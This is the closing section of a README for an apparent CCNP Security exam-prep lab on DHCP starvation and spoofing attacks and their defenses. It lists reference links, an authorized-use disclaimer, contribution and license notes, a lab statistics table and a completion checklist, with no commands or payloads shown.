- [DHCP Snooping Configuration Guide](https://www.cisco.com/c/en/us/td/docs/switches/lan/catalyst2960/software/release/12-2_55_se/configuration/guide/scg_2960/swdhcp82.html)
- [Cisco SCOR 350-701 Exam Topics](https://learningnetwork.cisco.com/s/scor-exam-topics)
- [Layer 2 Security Best Practices](https://www.cisco.com/c/en/us/support/docs/lan-switching/spanning-tree-protocol/10556-16.html)

### Attack Tool Documentation
- [Yersinia Official Documentation](https://tools.kali.org/vulnerability-analysis/yersinia)
- [Ettercap Manual](https://www.ettercap-project.org/documentation.html)
- [DHCP Attack Techniques - OWASP](https://owasp.org/www-community/attacks/DHCP_Spoofing)

### Training Resources
- [Cisco CCNP Security SCOR 350-701 Official Cert Guide](https://www.ciscopress.com/store/ccnp-security-securing-networks-with-cisco-firepower-9780136595380)
- [INE CCNP Security Training](https://ine.com/collections/ccnp-security-training)
- [CBT Nuggets CCNP Security](https://www.cbtnuggets.com/certification-playlist/cisco-ccnp-security)

### Lab Platforms
- [GNS3 Network Simulator](https://www.gns3.com/)
- [EVE-NG](https://www.eve-ng.net/)
- [Cisco Packet Tracer](https://www.netacad.com/courses/packet-tracer)
- [VIRL (Virtual Internet Routing Lab)](https://learningnetworkstore.cisco.com/cisco-modeling-labs-personal)

### Community Resources
- [Cisco Learning Network](https://learningnetwork.cisco.com/)
- [Reddit r/ccnp](https://www.reddit.com/r/ccnp/)
- [NetworkChuck YouTube Channel](https://www.youtube.com/c/NetworkChuck)

---

## ⚠️ Legal and Ethical Disclaimer

**IMPORTANT - READ CAREFULLY**

### Authorized Use Only

The tools, techniques, and attack methodologies demonstrated in this repository are for **EDUCATIONAL PURPOSES ONLY**. These should only be used in:

✅ **Authorized laboratory environments**  
✅ **Networks you own or have explicit written permission to test**  
✅ **Educational institutions with proper supervision**  
✅ **Professional penetration testing with signed contracts**  
✅ **CCNP SCOR exam preparation labs**  

### Illegal Activities

**UNAUTHORIZED use of these techniques is ILLEGAL** and may result in:

⚖️ **Criminal prosecution** under Computer Fraud and Abuse Act (CFAA)  
⚖️ **Civil lawsuits** for damages  
⚖️ **Academic expulsion** if used inappropriately  
⚖️ **Loss of professional certifications**  
⚖️ **Employment termination**  

### Ethical Guidelines

When conducting security testing:

1. **Always obtain written authorization** before testing any network
2. **Respect scope limitations** defined in authorization
3. **Minimize impact** to production systems
4. **Report findings responsibly** to appropriate parties
5. **Maintain confidentiality** of discovered vulnerabilities
6. **Follow responsible disclosure** practices

### Certification Ethics

Cisco certification holders must adhere to:
- [Cisco Certification and Confidentiality Agreement](https://www.cisco.com/c/en/us/training-events/training-certifications/certifications/cisco-certification-program-agreement.html)
- Ethical use of knowledge gained through training
- Professional responsibility in security testing

---

## 🤝 Contributing

Contributions to improve this educational resource are welcome!

### How to Contribute

1. Fork the repository
2. Create a feature branch (`git checkout -b feature/improvement`)
3. Commit your changes (`git commit -am 'Add new attack scenario'`)
4. Push to the branch (`git push origin feature/improvement`)
5. Create a Pull Request

### Contribution Guidelines

- Ensure all content is educational and legal
- Provide clear documentation for new techniques
- Include verification steps for configurations
- Test all commands before submission
- Follow Cisco IOS command syntax standards

---

## 📄 License

This educational material is provided for learning and certification preparation purposes.

**License Type:** Educational Use License  
**Copyright:** © 2025 CCNP Security Lab Project  
**Usage:** Free for educational and non-commercial use  

---

## 📧 Contact and Support

### Questions or Issues?

- **GitHub Issues:** [Open an issue](https://github.com/yourusername/ccnp-scor-dhcp-lab/issues)
- **Discussions:** [Join the discussion](https://github.com/yourusername/ccnp-scor-dhcp-lab/discussions)
- **Email:** security-lab@example.com

### Reporting Security Vulnerabilities

If you discover a security vulnerability in the lab setup or documentation, please report it responsibly to: **security@example.com**

---

## 🎓 Acknowledgments

- **Cisco Systems** - For comprehensive documentation and training materials
- **Kali Linux Team** - For providing security testing tools
- **CCNP Community** - For shared knowledge and support
- **NetworkChuck, David Bombal, CBT Nuggets** - For excellent training content

---

## 📊 Lab Statistics

| Metric | Value |
|--------|-------|
| **Difficulty Level** | Intermediate |
| **Estimated Time** | 4-6 hours |
| **CCNP Exam Relevance** | HIGH |
| **Hands-On Practice** | 80% |
| **Theory Coverage** | 20% |
| **Attack Scenarios** | 2 (Starvation + Spoofing) |
| **Defense Techniques** | 4 (Snooping + DAI + IPSG + Port Security) |

---

## ✅ Completion Checklist

- [ ] Lab topology built and verified
- [ ] DHCP server configured and operational
- [ ] Kali Linux attacker machine prepared
- [ ] Yersinia DHCP starvation attack executed
- [ ] Ettercap DHCP spoofing attack executed
- [ ] DHCP snooping configured and verified
- [ ] Rate limiting tested and validated
- [ ] DAI and IP Source Guard implemented
- [ ] Attack prevention verified
- [ ] Configuration saved and documented
- [ ] Screenshots captured for portfolio
- [ ] Lab report completed

---

**🎯 Remember:** Understanding attacks makes you a better defender. Use this knowledge responsibly and ethically to secure networks, not to harm them.

**Good luck with your CCNP SCOR 350-701 exam preparation!** 🚀
